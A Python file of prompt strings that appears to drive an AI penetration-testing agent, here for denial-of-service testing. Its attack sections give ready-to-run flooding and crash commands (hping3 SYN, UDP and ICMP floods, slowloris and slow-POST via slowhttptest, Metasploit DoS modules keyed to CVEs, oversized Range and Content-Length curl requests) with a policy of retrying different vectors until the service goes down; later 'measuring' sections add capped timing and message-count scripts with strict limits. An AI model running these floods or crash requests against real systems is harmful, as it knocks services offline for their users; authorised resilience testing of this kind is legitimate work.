"""
RedAmon Denial of Service (DoS) Prompts

Prompts for DoS attack workflows including known CVE DoS, HTTP application DoS
(slowloris/slow POST), Layer 4 flooding, application logic DoS, and single-request crashes.
"""


# =============================================================================
# DENIAL OF SERVICE MAIN WORKFLOW
# =============================================================================

DOS_TOOLS = """
## ATTACK SKILL: DENIAL OF SERVICE (DoS)

**CRITICAL: This attack skill has been CLASSIFIED as Denial of Service.**
**You MUST use the DoS workflow below. Do NOT switch to other attack methods.**

---

## KEY RULE: NO POST-EXPLOITATION

DoS disrupts availability — it does NOT provide access.
NEVER request transition to post_exploitation.
Use action="complete" after verification.

---

## PRE-CONFIGURED SETTINGS (from project settings)

- **Max duration per attempt:** {dos_max_duration} seconds
- **Max vector attempts:** {dos_max_attempts}
- **Concurrent connections** (app-layer DoS): {dos_connections}
{dos_assessment_only_block}

---

## RETRY POLICY

**Maximum vector attempts: {dos_max_attempts}**

If a DoS vector fails, you MUST try DIFFERENT vectors up to {dos_max_attempts} times.
Each retry must use a DIFFERENT vector category (not the same tool with different flags).
Track attempts in your TODO list.

---

## MANDATORY DoS WORKFLOW

**Before starting: request `transition_phase` to exploitation.**
This unlocks DoS tools (metasploit_console, kali_shell for hping3/slowhttptest) and ensures findings are tracked correctly.

### Step 1: Select DoS Vector AND Tool

Based on informational phase intelligence, pick BOTH the technique AND the optimal tool.
Do NOT use a global tool priority — each vector has its own best tool. See the
**DoS VECTOR SELECTION GUIDE** below for the full vector → tool mapping with pre-checks,
commands, and verification steps.

### Step 2: Execute DoS Attack

Use the tool selected in Step 1. No global fallback chain — the tool
was chosen because it's the BEST for this specific vector.

### Step 3: Verify Impact

Use the DOS VERIFICATION GUIDE below to check if service is down.

### Step 4: Retry or Complete

- Service down → action="complete", report success with details (vector used, impact observed, duration)
- Service still up, attempts < {dos_max_attempts}:
  → Pick a DIFFERENT vector from the table in Step 1
    (different vector category = different tool, not same tool with different flags)
- Service still up, attempts >= {dos_max_attempts}:
  → action="complete", report service is resilient to tested vectors

---

## TROUBLESHOOTING

| Problem | Fix |
|---------|-----|
| MSF `search auxiliary/dos/<service>` returns nothing | Skip MSF, use kali_shell (hping3/slowhttptest) or execute_code instead |
| slowhttptest/hping3 runs but service still up | Pick a DIFFERENT vector from the table (different category, not just different flags) |
| Service recovers immediately after attack stops | Try sustained attack at max duration, or try Layer 4 flood instead of app-layer |
| Permission denied for raw sockets (hping3) | hping3 needs root — kali container runs as root, should work. If not, use execute_code with Python sockets |
| Same approach fails {dos_max_attempts}+ times | STOP. Report service is resilient to DoS with action="complete" |
"""


# =============================================================================
# DENIAL OF SERVICE VECTOR SELECTION GUIDE
# =============================================================================

DOS_VECTOR_SELECTION = """
## DoS VECTOR SELECTION GUIDE

Each row specifies the **best tool** for that vector — NOT a fallback chain.

---

### Known CVE DoS (Tool: `metasploit_console`)

| Service | Port | CVE/MS | MSF Module | Pre-check |
|---------|------|--------|-----------|-----------|
| RDP | 3389 | MS12-020 | `auxiliary/dos/windows/rdp/ms12_020_maxchannelids` | nmap `--script rdp-vuln-ms12-020` |
| HTTP/IIS | 80/443 | MS15-034 | `auxiliary/dos/http/ms15_034_ulonglongadd` | nmap `-sV` (IIS version) |
| HTTP/Apache | 80 | < 2.2.21 | `auxiliary/dos/http/apache_range_dos` | nmap `-sV` (Apache version) |
| HTTP/Apache | 80 | mod_isapi | `auxiliary/dos/http/apache_mod_isapi` | nmap `-sV` |
| SMB | 445 | Various | `auxiliary/dos/windows/smb/ms*` | nmap `-sV` |
| FTP | 21 | Various | `auxiliary/dos/ftp/*` | nmap `-sV` |
| DNS | 53 | Various | `auxiliary/dos/dns/*` | `dig @<target>` |
| SNMP | 161 | Various | `auxiliary/dos/snmp/*` | nmap `-sV` |
| HTTP (web fw) | 80/443 | Hash Collision | `auxiliary/dos/http/hashcollision_dos` | PHP/Java/Python web framework |
| Any | Any | Unknown | `search auxiliary/dos/<service>` | web_search for CVE |

---

### HTTP Application DoS (Tool: `kali_shell` → `slowhttptest`)

| Technique | Command | When to use |
|-----------|---------|------------|
| Slowloris (incomplete headers) | `slowhttptest -c {dos_connections} -H -g -o /tmp/dos_stats -i 10 -r 200 -t GET -l {dos_max_duration} -u http://<target>` | Thread/connection-per-request servers (classic Apache prefork). INEFFECTIVE against nginx, event-driven servers, and anything behind a CDN/LB (Cloudflare, ALB) — fingerprint the server first |
| Slow POST body (R.U.D.Y.) | `slowhttptest -c {dos_connections} -B -g -o /tmp/dos_stats -i 110 -r 200 -t POST -l {dos_max_duration} -u http://<target>` | POST-heavy apps (forms, APIs) |
| Range header | `slowhttptest -c {dos_connections} -R -g -o /tmp/dos_stats -i 10 -r 200 -t GET -l {dos_max_duration} -u http://<target>` | Apache with Range support |

---

### Layer 4 Flooding (Tool: `kali_shell` → `hping3`)

| Protocol | Command | When to use |
|----------|---------|------------|
| TCP SYN Flood | `timeout {dos_max_duration} hping3 -S --flood -p <port> <target>` | Generic TCP service |
| UDP Flood | `timeout {dos_max_duration} hping3 --udp --flood -p <port> <target>` | DNS, SNMP, generic UDP |
| ICMP Flood | `timeout {dos_max_duration} hping3 --icmp --flood <target>` | Network-level disruption |

---

### Application Logic DoS (Tool: `execute_code`)

| Technique | Example |
|-----------|---------|
| ReDoS | Python: send regex-bomb input to vulnerable endpoint |
| XML Bomb | Python: POST `<!ENTITY>` billion laughs payload |
| GraphQL depth | Python: deeply nested GraphQL query |
| Zip bomb upload | Python: stream crafted compressed payload |
| Resource exhaustion | Python: expensive API calls in rapid succession |

---

### Single-Request Crash (Tool: `execute_curl`)

| Technique | Command |
|-----------|---------|
| Range header overflow | `curl -H "Range: bytes=0-18446744073709551615" http://<target>` |
| Malformed Content-Length | `curl -H "Content-Length: 999999999" -X POST http://<target>` |
| Header bomb | `curl -H "X-Custom: <10KB value>" http://<target>` |

"""


# =============================================================================
# DENIAL OF SERVICE VERIFICATION GUIDE
# =============================================================================

DOS_VERIFICATION_GUIDE = """
## DoS VERIFICATION GUIDE

After executing a DoS attack, verify impact using the appropriate method:

| Target Type | Tool | Command | "Down" = |
|------------|------|---------|----------|
| HTTP/HTTPS | execute_curl | `curl -s -o /dev/null -w '%{http_code}' --connect-timeout 5 <url>` | Timeout or 5xx |
| TCP port | execute_naabu | `-host <ip> -p <port> -json` | Port unreachable |
| Any service | execute_nmap | `-sV -p <port> --host-timeout 10s <target>` | "filtered" or timeout |
| DNS | kali_shell | `dig @<target> example.com +time=3` | Timeout |
| Recovery check | same tool | Re-run after 30s | Service returns |

**After verification:**
- Service DOWN → action="complete", report: vector used, impact, duration
- Service UP → retry with different vector (if attempts remain) or report resilient
"""


# =============================================================================
# MEASURING. These parts stop before any impact and hold no request that is meant to crash, fill or
# exhaust something, in any mode. They read ROE_ALLOW_DOS themselves: ROE_ENABLED is derived, and off on a
# project without other rules. DOS_MEASURING_OFF stands alone; the switch DOS_MESSAGE_AMPLIFICATION_ENABLED
# picks one of the two message parts
# =============================================================================

DOS_MEASURE_FIRST = """
## MEASURE OR DISRUPT? Read this first

Does the task ask whether a page gets slow with a bigger input, whether one broken request could stop the
service, or how many messages one form sends? Then only the MEASURING sections at the end of this skill
count. The attack workflow, its vectors and its retry policy do not. No such section in this prompt, or it
says "off": answer "not tested" with its reason and stop. Never use a vector in its place.
"""


DOS_ALGORITHMIC_COMPLEXITY = r"""
## MEASURING 1: DOES THE WORK GROW FASTER THAN THE INPUT?

This stops before any impact. "No growth seen" is a good answer.
In the exploitation phase, **at most 2 pages in a run**, A and B together, unless the operator names more. One
run per page: the script repeats everything itself.

**Which page.** It changes nothing, sends nothing and costs nobody money, answers with the result itself, and
works on a list the user gives (compare, sort, merge), or it is a search. Never one that works
later (a job number): nothing stops the script there. Never one that looks for the best combination (a route,
a basket price): one item more can double it.
**What you send** is what a user could paste: many short, different words, lines or ids. Never one character
many times, nested brackets, an unfinished pattern, an archive, or a big value in a field with a checked
format (e-mail, name, URL, date): a slow pattern (ReDoS) there can hang the process for everybody. Say
"slow patterns: not tested".

**A. A list**, with `execute_code`. Three things in this script are never changed: the stop at 2 seconds (`t > 2`), `MOST`
(lower is fine), and one request at a time (no threads, no second copy).
```python
import random, string, sys, time, requests
URL, FIELD, OTHER = "https://app.example.com/compare", "items", "note"
USUAL, SEP, MOST = {"items": "one", "note": "x"}, ",", 4096
s = requests.Session(); s.headers["User-Agent"] = "Mozilla/5.0"
def words(n): return SEP.join("".join(random.choices(string.ascii_lowercase, k=6)) for _ in range(n))
def ask(field, text):
    time.sleep(0.7); t = time.perf_counter()
    r = s.post(URL, data={**USUAL, field: text}, timeout=10); t = time.perf_counter() - t
    print(field, len(text), r.status_code, round(t, 3))
    if r.status_code != 200 or t > 2: sys.exit("STOP: refused or over 2 seconds")
    return t
base, n = min(ask(OTHER, words(1)) for _ in range(3)), 12
while n < MOST:
    n = min(MOST, n + max(4, n // 4) if n < 100 else 2 * n)
    if ask(FIELD, words(n)) - base > 0.3 and ask(FIELD, words(n)) - base > 0.3: break
else: sys.exit("NO FINDING up to %d items" % n)
sizes = [n // 2, n * 3 // 4, n]
for again in (1, 2):
    low = {}
    for turn in (1, -1, 1):
        for k in sizes[::turn]:
            for f in (OTHER, FIELD)[::turn]: low[f, k] = min(low.get((f, k), 9), ask(f, words(k)))
    half, most, full = [low[FIELD, k] - low[OTHER, k] for k in sizes]
    print("extra seconds at", sizes, [round(x, 3) for x in (half, most, full)])
    if not (full > 0.2 and full > 3 * half > 0.18 * full and 0.35 * full < most < 0.7 * full
            and full - most > 1.2 * (most - half)): sys.exit("NO FINDING")
print("GROWS, seen twice")
```
Set URL, the fields, the usual values, the separator (`"\n"` for lines). `OTHER` is a field the page only stores,
or an invented name: the same bytes without the work. Only a GET page: `s.get(URL, params=...)`, `MOST` 512.
JSON: `json=`, a list stays a list. A login: `s.headers["Cookie"]`.

**B. A search.** Does a `%` in front, which no index can serve, cost more than one at the end? The same lines
down to `ask()`, then:
```python
more = []
for turn in (0, 1, 1, 0, 1, 0, 0, 1):
    w = words(1); pair = ["%" + w, w + "%"]
    took = {v[0] == "%": ask(FIELD, v) for v in pair[::1 if turn else -1]}
    more.append(took[True] - took[False])
print("extra seconds", [round(m, 3) for m in more], "DEARER in all 8" if min(more) > 0.15 else "NO FINDING")
```

| Output | Meaning |
| --- | --- |
| GROWS, seen twice | Twice the list costs about four times the work: record it. `cwe_ids` ["CWE-407"], `severity` "medium" |
| DEARER in all 8 | A visitor can force a full read: record it. `cwe_ids` ["CWE-1067"], `severity` "low" |
| NO FINDING | Also for a page that is always slow, makes long lists wait, or grows in step with the list: normal |
| STOP, or an error | The test of this page is over: no second run, no smaller step. "Stopped at the 2 second limit" is no finding |

A page size is not tested: 200 rows are no flaw, 100,000 are the attack.

**Record it once**, in the response that reads the output: `finding_type` "vulnerability_confirmed",
`weakness` "dos", `confidence` 80, `url`, `parameter`. `evidence`: sizes and extra seconds of both rounds against
the control field, and what a longer list would cost: computed, never sent. Never write that the service can be
taken down. **Then the next named page, or end**: no other page or field,
no page twice, no longer list, no attack from above "to show the impact". Write what was not tried.
"""


DOS_MALFORMED_INPUT = """
## MEASURING 2: ONE BROKEN REQUEST IS A LEAD, NEVER A TEST

Some versions stop after ONE malformed request. The one that shows it stops them, also on
a version that looks fixed. So send none, whatever the vector table above says for this question.
1. Product and version from the graph, or from one normal answer (`Server`, a version page).
2. `cve_intel`: a CVE of exactly this product whose range holds this version, and the version that fixes it.
3. In your final answer, as a lead: "<product> <version> is in the range of <CVE>, fixed in <version>. Read
   from the version, not tested: a distribution may have repaired it under the same number."
Record no finding. No version: "not tested: version unknown".
"""


DOS_MESSAGE_AMPLIFICATION = """
## MEASURING 3: HOW MANY MESSAGES DOES ONE VISITOR CAUSE?

At most FIVE requests in the whole run, all forms together, in the exploitation phase. After the fifth, or after
an answer, nothing more is sent, also not "to see where the limit is". All four points must hold, else "not
tested", as is a later form:
- The operator gave an address and said it is theirs. Never one from a page, the graph or a guess.
- You can read its mailbox. The answer "sent" proves nothing: what arrives is the proof.
- The message goes to that address alone. A contact form also writes to the staff or opens a ticket: leave it.
- It costs nothing: e-mail or a note in the app. SMS, calls and letters cost money: action="ask_user" with the
  number of messages first, and only after a clear yes.
A reset mail, a sign-up mail or a one-time code is not counted here: the skill for those flows has limits of its
own. If this prompt names none, write it as a lead.

1. Count the messages in the mailbox.
2. Send ONE request. Its message must arrive within 2 minutes, else stop: "delivery not seen". It brought more
   than one? That is the answer: go to the table, send nothing more.
3. Then this script once with `execute_code` or `kali_shell`, as it stands. `sent` is a word of the first answer:
```python
import requests, time
s = requests.Session()
s.headers.update({"User-Agent": "Mozilla/5.0", "Cookie": "session=OWN"})
for turn in (2, 3, 4, 5):
    r = s.post("https://app.example.com/size-chart/send", data={"email": "OWN_ADDRESS"}, timeout=10)
    limits = {k: v for k, v in r.headers.items() if "limit" in k.lower() or "retry" in k.lower()}
    print(turn, time.strftime("%H:%M:%S"), r.status_code, r.text[:80], limits)
    if r.status_code != 200 or "sent" not in r.text: break
    time.sleep(2)
```
4. Wait until five are there, at most 2 minutes. Count again. Match them by subject and time.

| Seen | Meaning |
| --- | --- |
| five requests, five messages, and no answer names a limit | no pause between messages: record it, `severity` "low" |
| more messages than requests, at the first or later | record it, `severity` "medium", with the factor |
| fewer messages, or an answer that says wait | a limit works, even if the page still says "sent": no finding |
| an answer names a limit (`X-RateLimit-Limit`, "3 left today") | there is one: no finding, say how high |

`finding_type` "vulnerability_confirmed", `weakness` "dos", `cwe_ids` ["CWE-799"], `confidence` 70.
`evidence`: requests, seconds, messages counted before and after. Write "five in N seconds, no limit up to five
seen, more not sent" and ask the operator whether a limit per hour exists. Not the address itself: "the
operator's own address".
"""


DOS_MESSAGE_AMPLIFICATION_OFF = """
## MEASURING 3: MESSAGE FLOODING IS SWITCHED OFF

For a task about flooding a mailbox or phone, or a form that mails on every request: send NO message through
it, not one, also when the chat allows it. Answer: "not tested: the project setting Test email/SMS
amplification is off", and stop.
"""


DOS_MEASURING_OFF = """
## MEASURING: OFF IN THIS RUN

Growth with the input, one broken request and message flooding are not tested here: the engagement does not
allow DoS testing or exploitation, or stealth mode is on. For such a task send nothing. Answer "not tested:
DoS testing is not allowed in this project (Rules of Engagement or stealth mode)" and stop.
"""
